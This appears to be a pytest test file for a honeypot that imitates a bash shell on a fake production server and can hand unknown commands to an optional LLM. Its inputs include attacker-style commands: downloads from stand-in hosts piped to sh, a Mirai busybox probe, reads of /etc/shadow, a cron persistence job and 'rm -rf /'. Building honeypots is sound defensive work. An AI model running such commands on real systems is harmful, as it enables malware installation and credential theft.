"""The fake shell must answer like bash, and every command must tell the same story."""

import pytest

from conftest import Session
from mirage import llm, machine
from mirage.persona import motd


# ---------- lines, pipes, redirects ----------
@pytest.mark.parametrize("line, expected", [
    ("cd /tmp && pwd", "/tmp\n"),
    ("cd /tmp | id -u; pwd", "0\n/root\n"),
    ("(cd /tmp; pwd); pwd", "/tmp\n/root\n"),
    ("cat nofile && echo yes || echo no", "cat: nofile: No such file or directory\nno\n"),
    ("nosuch; echo $?", "-bash: nosuch: command not found\n127\n"),
    ("echo hi > a 2>&1; cat < a; wc -l a", "hi\n1 a\n"),
    ("ls /nope 2>/dev/null; echo $?", "2\n"),
    ("ls /nope 2>&1 | wc -l", "1\n"),
    ("echo x > /no/dir", "-bash: /no/dir: No such file or directory\n"),
    ('echo "I am $(whoami) in `pwd`"', "I am root in /root\n"),
    ("A=5 B=6; echo $A$B", "56\n"),
    ("export X='a b'; echo $X", "a b\n"),
    ('echo "cost: \\$5 > 3"', "cost: $5 > 3\n"),
    ("echo aWQgLXUK | base64 -d | bash", "0\n"),
    ('bash -c "id -u; pwd"', "0\n/root\n"),
    ("printf 'id -u\\n' > s.sh; ./s.sh; chmod +x s.sh; ./s.sh", "-bash: ./s.sh: Permission denied\n0\n"),
    ("/bin/ls /home", "admin  deploy\n"),
    ('echo -e "\\x6f\\x6b"', "ok\n"),
    ("/bin/busybox MIRAI", "MIRAI: applet not found\n"),
    ("echo a > f1; echo b > f2; cat f*", "a\nb\n"),
    ('echo "*" \'?\'', "* ?\n"),
    ("exit 3; id", ""),
])
def test_answers_like_bash(root, line, expected):
    assert root.type(line) == expected


def test_exit_ends_the_session(root):
    root.type("exit 3")
    assert root.shell.finished and root.shell.last_code == 3


def test_prompt_follows_the_folder(root):
    assert root.shell.prompt() == "root@prod-db-01:~# "
    root.type("mkdir /rootkit; cd /rootkit")
    assert root.shell.prompt() == "root@prod-db-01:/rootkit# "


def test_errors_look_different_without_a_terminal(cfg):
    assert Session(cfg, interactive=False).type("foo") == "bash: line 1: foo: command not found\n"


# ---------- files ----------
def test_files_stay_where_the_attacker_put_them(root):
    root.type("mkdir -p /tmp/.x/y && cd /tmp/.x && echo hello > y/a.txt", "cp -r y z; mv z/a.txt b.txt; rm -rf y")
    assert root.type("find .") == ".\n./b.txt\n./z\n"
    assert root.type("cat b.txt") == "hello\n"


def test_ls_counts_agree_with_wc(root):
    names = root.type("ls /etc | cat").splitlines()
    assert root.type("ls /etc | wc -l") == f"{len(names)}\n"
    size = root.type("wc -c < /etc/passwd").strip()
    assert f" {size} " in root.type("ls -l /etc/passwd")


def test_chmod_changes_the_mode(root):
    root.type("touch a; chmod 750 a")
    assert root.type("ls -l a").startswith("-rwxr-x---")
    root.type("chmod go=,u-x a")
    assert root.type("ls -l a").startswith("-rw-------")


def test_rm_refuses_to_delete_everything(root):
    assert "dangerous" in root.type("rm -rf /")
    assert root.type("ls / | wc -l") != "0\n"


def test_normal_user_cannot_read_secrets_but_sudo_can(admin):
    assert admin.type("cat /etc/shadow") == "cat: /etc/shadow: Permission denied\n"
    assert admin.type("cat /root/notes.txt") == "cat: /root/notes.txt: Permission denied\n"  # closed folder above it
    assert admin.type("sudo head -1 /etc/shadow").startswith("root:$6$")
    assert admin.type("whoami") == "admin\n"
    assert admin.type("sudo su -", "whoami; pwd") == "root\n/root\n"


def test_crontab_remembers_the_job(root):
    root.type('(crontab -l 2>/dev/null; echo "* * * * * /tmp/x") | crontab -')
    assert root.type("crontab -l") == "* * * * * /tmp/x\n"


# ---------- text tools ----------
@pytest.mark.parametrize("line, expected", [
    ("cat /proc/cpuinfo | grep name | wc -l", "4\n"),
    ("grep -c ^root: /etc/passwd", "1\n"),
    ("grep -E '(admin|deploy)' /etc/passwd | cut -d: -f1,3", "admin:1000\ndeploy:1001\n"),
    ("grep 'ad.*bash$' /etc/passwd | cut -d: -f1", "admin\n"),
    ("grep -v nologin /etc/passwd | grep -vc false", "4\n"),
    ("ps aux | grep '[m]ysqld' | awk '{print $2}'", "934\n"),
    ("head -1 /etc/passwd", "root:x:0:0:root:/root:/bin/bash\n"),
    ("tail -n +15 /etc/passwd | awk -F: '{print $1, $NF}'", "deploy /bin/bash\n"),
    ("printf 'b\\na\\nb\\n' | sort | uniq -c", "      1 a\n      2 b\n"),
    ("printf '10\\n9\\n' | sort -n", "9\n10\n"),
    ("df -h | head -n 3 | awk 'FNR == 3 {print $2;}'", "78G\n"),
])
def test_text_tools(root, line, expected):
    assert root.type(line) == expected


# ---------- one story ----------
def test_all_numbers_agree(root):
    welcome = motd(root.shell.state.now)
    assert f"{100 * machine.MEM_USED // machine.MEM_TOTAL}%" in welcome
    shown = len(root.type("ps aux").splitlines()) - 2  # without the title and `ps` itself
    assert f"Processes:             {shown}\n" in welcome
    assert root.type("free -k | grep Mem | awk '{print $2}'").strip() in root.type("grep MemTotal /proc/meminfo")
    assert root.type("uname -r").strip() in root.type("cat /proc/version")
    assert root.type("hostname") == root.type("cat /etc/hostname")


def test_w_shows_the_address_of_the_attacker(root):
    assert "203.0.113.9" in root.type("w")


def test_which_agrees_with_the_shell(root):
    assert root.type("which wget") == "/usr/bin/wget\n"
    root.type("rm /usr/bin/wget")
    assert root.type("wget http://198.51.100.7/x") == "-bash: wget: command not found\n"


# ---------- downloads ----------
def test_download_is_logged_but_never_happens(root, monkeypatch):
    def no_network(*args, **kwargs):
        raise AssertionError("the honeypot tried to use the network")

    monkeypatch.setattr("socket.socket.connect", no_network)
    monkeypatch.setattr("socket.getaddrinfo", no_network)
    screen = root.type("cd /tmp && wget http://evil.example/bot.sh; chmod 777 bot.sh; ./bot.sh; ls -l bot.sh")
    assert "‘bot.sh’ saved" in screen and "-rwxrwxrwx 1 root root" in screen
    root.type("curl -sO http://198.51.100.7:8080/x.arm7", "wget -q -O- http://198.51.100.7/a | sh")
    assert [event["url"] for event in root.events("download")] == [
        "http://evil.example/bot.sh", "http://198.51.100.7:8080/x.arm7", "http://198.51.100.7/a"]


# ---------- the optional LLM ----------
@pytest.fixture
def with_llm(cfg):
    from dataclasses import replace
    return Session(replace(cfg, llm_enabled=True))


def test_llm_answers_only_unknown_commands(with_llm, monkeypatch):
    asked = []

    async def chat(cfg, messages):
        asked.append(messages[-1]["content"])
        return "line one\nline two"

    monkeypatch.setattr(llm, "chat", chat)
    assert with_llm.type("ls /home") == "admin  deploy\n"
    assert with_llm.type("docker ps | wc -l") == "2\n"
    assert with_llm.type("docker ps") == "line one\nline two\n"
    assert asked == ["docker ps"]  # the second answer came from the cache


def test_llm_failure_is_not_remembered(with_llm, monkeypatch):
    answers = iter([llm.LLMError("timeout"), "fine"])

    async def chat(cfg, messages):
        answer = next(answers)
        if isinstance(answer, Exception):
            raise answer
        return answer

    monkeypatch.setattr(llm, "chat", chat)
    assert with_llm.type("docker ps") == "-bash: docker: command not found\n"
    assert with_llm.type("docker ps") == "fine\n"


def test_llm_is_never_asked_when_it_is_off(root, monkeypatch):
    async def chat(cfg, messages):
        raise AssertionError("the LLM is off")

    monkeypatch.setattr(llm, "chat", chat)
    assert root.type("docker ps") == "-bash: docker: command not found\n"
    assert root.events("output")[0]["unknown"] == ["docker"]


def test_mkdir_p_makes_every_missing_folder_or_none(root, admin):
    root.type("mkdir -p /tmp/a/b/c; echo x > /tmp/file")
    assert root.type("find /tmp/a") == "/tmp/a\n/tmp/a/b\n/tmp/a/b/c\n"
    assert root.type("mkdir -p /tmp/a/b/c") == ""
    assert "Not a directory" in root.type("mkdir -p /tmp/file/b/c")
    assert "No such file or directory" in root.type("mkdir /tmp/no/b")
    assert "No space left on device" in root.type("mkdir -p /tmp/deep" + "/a" * 1500)
    assert root.type("ls -d /tmp/deep").startswith("ls: cannot access")
    assert "Permission denied" in admin.type("mkdir -p /etc/a/b")
    assert admin.type("mkdir -p /tmp/mine/b; ls /tmp/mine") == "b\n"
